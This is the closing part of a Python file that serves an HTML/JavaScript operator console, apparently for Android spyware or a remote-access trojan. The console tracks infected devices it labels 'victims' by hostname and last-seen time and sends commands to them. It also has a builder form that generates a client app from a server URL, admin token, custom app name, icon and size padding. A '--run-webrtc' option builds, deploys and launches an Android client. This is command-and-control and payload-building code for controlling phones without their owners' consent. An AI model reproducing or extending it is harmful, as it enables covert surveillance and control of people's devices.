      const y = rowsInCol === 1 ? H * 0.5 : topPad + (row + 0.5) * (usableH / rowsInCol);
      const x = rightX + col * colGap;
      const age = v.last_seen ? Math.max(0, Math.floor(now - v.last_seen)) : -1;
      const status = (age >= 0 && age < 10) ? 'online' : (age >= 0 && age < 60 ? 'idle' : 'offline');
      const ageTxt = age < 0 ? '?' : (age < 60 ? age + 's' : Math.floor(age/60) + 'm');
      return {
        type:'victim', vid:v.vid, x, y, r:nodeR,
        label: v.hostname || v.vid,
        sub: (v.os || 'android') + ' · ' + ageTxt,
        status,
        selected: v.vid === state.selectedVid,
        _flash: prevFlash.get(v.vid) || 0
      };
    });
  },
  updateVictimStatuses(){
    const now = Date.now()/1000;
    for(const vn of this.victimNodes){
      if(!vn.vid) continue;
      const v = state.victims.find(x => x.vid === vn.vid);
      if(!v) continue;
      const age = v.last_seen ? Math.max(0, Math.floor(now - v.last_seen)) : -1;
      vn.status = (age >= 0 && age < 10) ? 'online' : (age >= 0 && age < 60 ? 'idle' : 'offline');
      vn.selected = (vn.vid === state.selectedVid);
    }
  },
  fireCommand(direction){
    if(!this.coreNodes.length) return;
    const targetVid = state.selectedVid;
    this.commandPackets.push({
      direction, vid:targetVid, progress:0,
      speed:direction==='send'?2.1:2.5,
      color:direction==='send'?'#22d3ee':'#4ade80'
    });
    if(direction === 'send'){
      const vn = this.victimNodes.find(v => v.vid === targetVid) || this.victimNodes[0];
      if(vn) vn._flash = this._t + 0.45;
    } else {
      if(this.coreNodes[0]) this.coreNodes[0]._flash = this._t + 0.45;
    }
  },
  loop(){ this._t+=0.016; this.updateVictimStatuses(); this.step(); this.draw(); this._raf=requestAnimationFrame(()=>this.loop()); },
  step(){ for(let i=this.commandPackets.length-1;i>=0;i--){ const p=this.commandPackets[i]; p.progress+=p.speed*0.016; if(p.progress>=1)this.commandPackets.splice(i,1); } },
  bezierPoint(a, b, t){
    const mx = (a.x + b.x) * 0.5;
    const u = 1 - t;
    const x = u*u*u*a.x + 3*u*u*t*mx + 3*u*t*t*mx + t*t*t*b.x;
    const y = u*u*u*a.y + 3*u*u*t*a.y + 3*u*t*t*b.y + t*t*t*b.y;
    return {x, y};
  },
  draw(){
    const c=this.ctx; if(!c)return;
    c.clearRect(0,0,this.W,this.H);
    if(this._bgPattern){c.fillStyle=this._bgPattern;c.fillRect(0,0,this.W,this.H);}
    this.drawEdges(c);
    this.drawFlowDots(c);
    this.drawCommandPackets(c);
    this.coreNodes.forEach(n=>this.drawNode(c,n));
    this.victimNodes.forEach(n=>this.drawNode(c,n));
  },
  drawEdges(c){
    for(let i=0;i<this.coreNodes.length-1;i++){
      const a=this.coreNodes[i], b=this.coreNodes[i+1];
      const gap=a.r+10, dx=b.x-a.x, dy=b.y-a.y, len=Math.hypot(dx,dy)||1, ux=dx/len, uy=dy/len;
      const sx=a.x+ux*gap, sy=a.y+uy*gap, ex=b.x-ux*gap, ey=b.y-uy*gap;
      c.beginPath(); c.moveTo(sx,sy); c.lineTo(ex,ey);
      c.strokeStyle='rgba(250,250,250,0.14)'; c.lineWidth=1.5; c.stroke();
    }
    const hub = this.coreNodes[2];
    if(!hub) return;
    for(const vn of this.victimNodes){
      const col = STATUS_COLOR[vn.status] || '#6b6b73';
      const mx = (hub.x + vn.x) * 0.5;
      c.save();
      c.beginPath();
      c.moveTo(hub.x + hub.r + 6, hub.y);
      c.bezierCurveTo(mx, hub.y, mx, vn.y, vn.x - vn.r - 8, vn.y);
      if(vn.status === 'offline') c.setLineDash([4,4]);
      c.strokeStyle = vn.selected ? hexA('#22d3ee', 0.65) : (vn.status==='online' ? hexA(col, 0.35) : 'rgba(250,250,250,0.10)');
      c.lineWidth = vn.selected ? 2.2 : 1.4;
      c.stroke();
      c.restore();
    }
  },
  drawFlowDots(c){
    const speed=65;
    for(let i=0;i<this.coreNodes.length-1;i++){
      const a=this.coreNodes[i], b=this.coreNodes[i+1];
      const dx=b.x-a.x, dy=b.y-a.y, len=Math.hypot(dx,dy)||1;
      const numDots=Math.max(2,Math.floor(len/48));
      for(let k=0;k<numDots;k++){
        const u=((this._t*speed+k*(len/numDots)+i*13)%len)/len;
        c.beginPath(); c.arc(a.x+dx*u, a.y+dy*u, 1.8, 0, Math.PI*2);
        c.fillStyle='rgba(34,211,238,0.45)'; c.fill();
      }
    }
    const hub = this.coreNodes[2];
    if(!hub) return;
    const startPt = {x: hub.x + hub.r + 6, y: hub.y};
    this.victimNodes.forEach((vn, idx) => {
      if(vn.status === 'offline' || !vn.vid) return;
      const endPt = {x: vn.x - vn.r - 8, y: vn.y};
      const col = vn.status === 'online' ? '#4ade80' : '#fbbf24';
      for(let k=0; k<2; k++){
        const t = ((this._t * 0.45 + k * 0.5 + idx * 0.17) % 1);
        const pt = this.bezierPoint(startPt, endPt, t);
        c.beginPath(); c.arc(pt.x, pt.y, 2, 0, Math.PI*2);
        c.fillStyle = hexA(col, 0.7); c.fill();
      }
    });
  },
  drawCommandPackets(c){
    const hub = this.coreNodes[2];
    if(!hub) return;
    const posAt = (pos, vn) => {
      const clamped = Math.max(0, Math.min(3, pos));
      if(clamped < 2){
        const idx = Math.min(1, Math.floor(clamped));
        const frac = clamped - idx;
        const a = this.coreNodes[idx], b = this.coreNodes[idx+1];
        return {x: a.x + (b.x - a.x) * frac, y: a.y + (b.y - a.y) * frac};
      }
      return this.bezierPoint({x:hub.x+hub.r+6,y:hub.y}, {x:vn.x-vn.r-8,y:vn.y}, clamped - 2);
    };
    for(const p of this.commandPackets){
      const vn = this.victimNodes.find(v => v.vid === p.vid) || this.victimNodes[0];
      if(!vn) continue;
      let pos = p.progress * 3;
      if(p.direction === 'reply') pos = 3 - pos;
      const head = posAt(pos, vn);
      const trailStep = p.direction === 'reply' ? 0.22 : -0.22;
      c.save();
      c.beginPath();
      for(let s=0; s<=8; s++){
        const tp = posAt(pos + trailStep * (s / 8), vn);
        if(s === 0) c.moveTo(tp.x, tp.y); else c.lineTo(tp.x, tp.y);
      }
      c.strokeStyle = hexA(p.color, 0.75);
      c.lineWidth = 2.4;
      c.lineCap = 'round';
      c.stroke();
      const g=c.createRadialGradient(head.x,head.y,0,head.x,head.y,15);
      g.addColorStop(0,p.color); g.addColorStop(0.45,hexA(p.color,0.5)); g.addColorStop(1,hexA(p.color,0));
      c.fillStyle=g; c.beginPath(); c.arc(head.x,head.y,15,0,Math.PI*2); c.fill();
      c.beginPath(); c.arc(head.x,head.y,3.2,0,Math.PI*2); c.fillStyle='#ffffff'; c.fill();
      c.font='9.5px ui-monospace,monospace';
      c.fillStyle=hexA(p.color,0.9);
      c.fillText(p.direction==='reply'?'RX·ACK':'TX·PKT', head.x + 8, head.y - 8);
      c.restore();
    }
  },
  drawNode(c, node){
    const {x,y,r,type,status}=node;
    const col=type==='victim'?STATUS_COLOR[status]:'#e4e4e7';
    if(node._flash&&this._t<node._flash){
      const rem=(node._flash-this._t)/0.45;
      c.beginPath(); c.arc(x,y,r+12+(1-rem)*18,0,Math.PI*2);
      c.strokeStyle=`rgba(74,222,128,${rem*0.85})`; c.lineWidth=2; c.stroke();
    }
    if(type==='victim'&&node.selected){
      c.beginPath(); c.arc(x,y,r+8,0,Math.PI*2);
      c.strokeStyle='rgba(34,211,238,0.85)'; c.lineWidth=2; c.stroke();
    } else if(type==='victim'&&node.vid&&this.hoverVid===node.vid){
      c.beginPath(); c.arc(x,y,r+6,0,Math.PI*2);
      c.strokeStyle='rgba(250,250,250,0.45)'; c.lineWidth=1.5; c.stroke();
    }
    if(type==='victim'&&status!=='offline'){
      const gr=c.createRadialGradient(x,y,r*0.5,x,y,r*2.2);
      gr.addColorStop(0,hexA(col,0.22)); gr.addColorStop(1,hexA(col,0));
      c.fillStyle=gr; c.beginPath(); c.arc(x,y,r*2.2,0,Math.PI*2); c.fill();
    }
    c.save(); c.translate(x,y);
    if(type==='console'){
      const w=r*1.9,h=r*1.3; const bg=c.createLinearGradient(0,-h/2,0,h/2); bg.addColorStop(0,'#2a2a30'); bg.addColorStop(1,'#141418');
      roundRect(c,-w/2,-h/2,w,h,4); c.fillStyle=bg; c.fill(); c.strokeStyle='rgba(250,250,250,0.3)'; c.lineWidth=1.2; c.stroke();
      c.fillStyle='rgba(34,211,238,0.8)'; c.fillRect(-w/2+4,-h/2+4,w/2,2);
      c.fillStyle='rgba(74,222,128,0.6)'; c.fillRect(-w/2+4,-h/2+9,w/3,1.5);
      c.fillStyle='rgba(250,250,250,0.4)'; c.fillRect(-w/2+4,-h/2+13,w/2.5,1.5);
      c.fillStyle='#2a2a30'; c.fillRect(-4,h/2,8,r*0.35); roundRect(c,-r*0.5,h/2+r*0.35,r,4,2); c.fill();
    } else if(type==='server'){
      const w=r*1.2,h=r*1.9; const bg=c.createLinearGradient(0,-h/2,0,h/2); bg.addColorStop(0,'#2a2a30'); bg.addColorStop(1,'#141418');
      roundRect(c,-w/2,-h/2,w,h,4); c.fillStyle=bg; c.fill(); c.strokeStyle='rgba(250,250,250,0.3)'; c.lineWidth=1.2; c.stroke();
      for(let i=0;i<3;i++){
        const uy=-h/2+6+i*((h-12)/3); const uh=(h-12)/3-3;
        c.fillStyle='rgba(20,20,24,0.9)'; roundRect(c,-w/2+4,uy,w-8,uh,2); c.fill();
        c.fillStyle=i===0?'#4ade80':'rgba(74,222,128,0.5)'; c.beginPath(); c.arc(w/2-7,uy+uh/2,2,0,Math.PI*2); c.fill();
        c.fillStyle='rgba(250,250,250,0.15)'; c.fillRect(-w/2+8,uy+uh/2-0.5,w-24,1);
      }
    } else if(type==='victim'){
      const w=r*1.1,h=r*1.85; const bg=c.createLinearGradient(0,-h/2,0,h/2); bg.addColorStop(0,'#2a2a30'); bg.addColorStop(1,'#141418');
      roundRect(c,-w/2,-h/2,w,h,9); c.fillStyle=bg; c.fill();
      c.strokeStyle=node.selected?'#22d3ee':(status==='offline'?'rgba(250,250,250,0.25)':col);
      c.lineWidth=node.selected?2:1.5; c.stroke();
      c.fillStyle='rgba(250,250,250,0.3)'; roundRect(c,-6,-h/2+4,12,2,1); c.fill();
      const sc=status==='offline'?'#0a0a0b':hexA(col,0.16);
      roundRect(c,-w/2+4,-h/2+9,w-8,h-22,3); c.fillStyle=sc; c.fill();
      if(status!=='offline'){
        c.fillStyle=hexA(col,0.7); c.fillRect(-w/2+7,-h/2+14,w-14,2);
        c.fillStyle=hexA(col,0.45); c.fillRect(-w/2+7,-h/2+18,w-14,1.5);
        c.fillRect(-w/2+7,-h/2+22,w-19,1.5);
      }
      c.fillStyle='rgba(250,250,250,0.35)'; c.beginPath(); c.arc(0,h/2-5,2.5,0,Math.PI*2); c.fill();
    }
    c.restore();
    const label=node.label&&node.label.length>20?node.label.substring(0,19)+'…':(node.label||'');
    if(label){
      c.font='500 10.5px ui-monospace, monospace';
      const tw=c.measureText(label).width;
      const pw=tw+12, ph=17, px=x-pw/2, py=y+r+8;
      c.fillStyle='rgba(10,10,11,0.88)'; roundRect(c,px,py,pw,ph,4); c.fill();
      c.strokeStyle=type==='victim'?(node.selected?'#22d3ee':hexA(col,0.5)):'rgba(250,250,250,0.15)';
      c.lineWidth=1; c.stroke();
      c.fillStyle=type==='victim'?(node.selected?'#22d3ee':col):'#e4e4e7';
      c.textAlign='center'; c.textBaseline='middle';
      c.fillText(label,x,py+ph/2+0.5);
      if(type==='victim'&&node.sub){
        c.font='500 9.5px ui-monospace, monospace';
        c.fillStyle='rgba(161,161,166,0.75)';
        c.fillText(node.sub, x, py+ph+9);
      }
    }
  }
};

function openBuild(){ $('b-url').value=state.server||''; $('b-token').value=state.admin||''; $('build').classList.add('show'); $('b-log').textContent='idle'; $('b-dl').style.display='none'; }
function closeBuild(){ $('build').classList.remove('show'); }
async function startBuild(){
  const url=$('b-url').value.trim().replace(/\/$/,''); const token=$('b-token').value.trim(); const name=$('b-name').value.trim(); const pad=parseFloat($('b-pad').value)||0;
  if(!url||!token){toast('url + token required');return;}
  let icon_b64=null; const f=$('b-icon').files[0];
  if(f) icon_b64 = await new Promise(res=>{const fr=new FileReader();fr.onload=()=>res(fr.result.split(',')[1]);fr.readAsDataURL(f);});
  $('b-go').disabled=true; $('b-log').textContent='starting…';
  try { await api('/api/build',{url,token,app_name:name,icon_b64,pad_mb:pad}); pollBuild(); }
  catch(e){ $('b-go').disabled=false; $('b-log').textContent='error: '+e.message; }
}
async function pollBuild(){
  try {
    const r = await fetch('/api/status').then(x=>x.json());
    const log = (r.log||[]).join('\n');
    $('b-log').textContent = log || 'building…';
    $('b-log').scrollTop = $('b-log').scrollHeight;
    if (r.state === 'done'){ $('b-go').disabled=false; $('b-dl').style.display='inline-block'; toast('build done'); return; }
    if (r.state === 'error'){ $('b-go').disabled=false; toast('build failed'); return; }
    setTimeout(pollBuild, 1500);
  } catch(e){ setTimeout(pollBuild, 2000); }
}

$('srv').value = state.server;
$('tok').value = state.admin;
setMobView('devices');
cleanCwd();
renderPrompt();
graph.init();
if (state.server && state.admin) {
  fetch('/api/session', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({server:state.server,admin:state.admin}) }).catch(()=>{});
  refreshVictims();
  setInterval(refreshVictims, 5000);
}
</script>
</body>
</html>
'''
    
def _serve():
    srv = _QuietServer(("0.0.0.0", PORT), Handler)
    print(f"drph console on http://0.0.0.0:{PORT}")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass

if __name__ == "__main__":
    import sys
    if len(sys.argv) > 1 and sys.argv[1] == "--run-webrtc":
        # Build, deploy, and launch the Android WebRTC client
        start_webrtc_flow()
    else:
        _serve()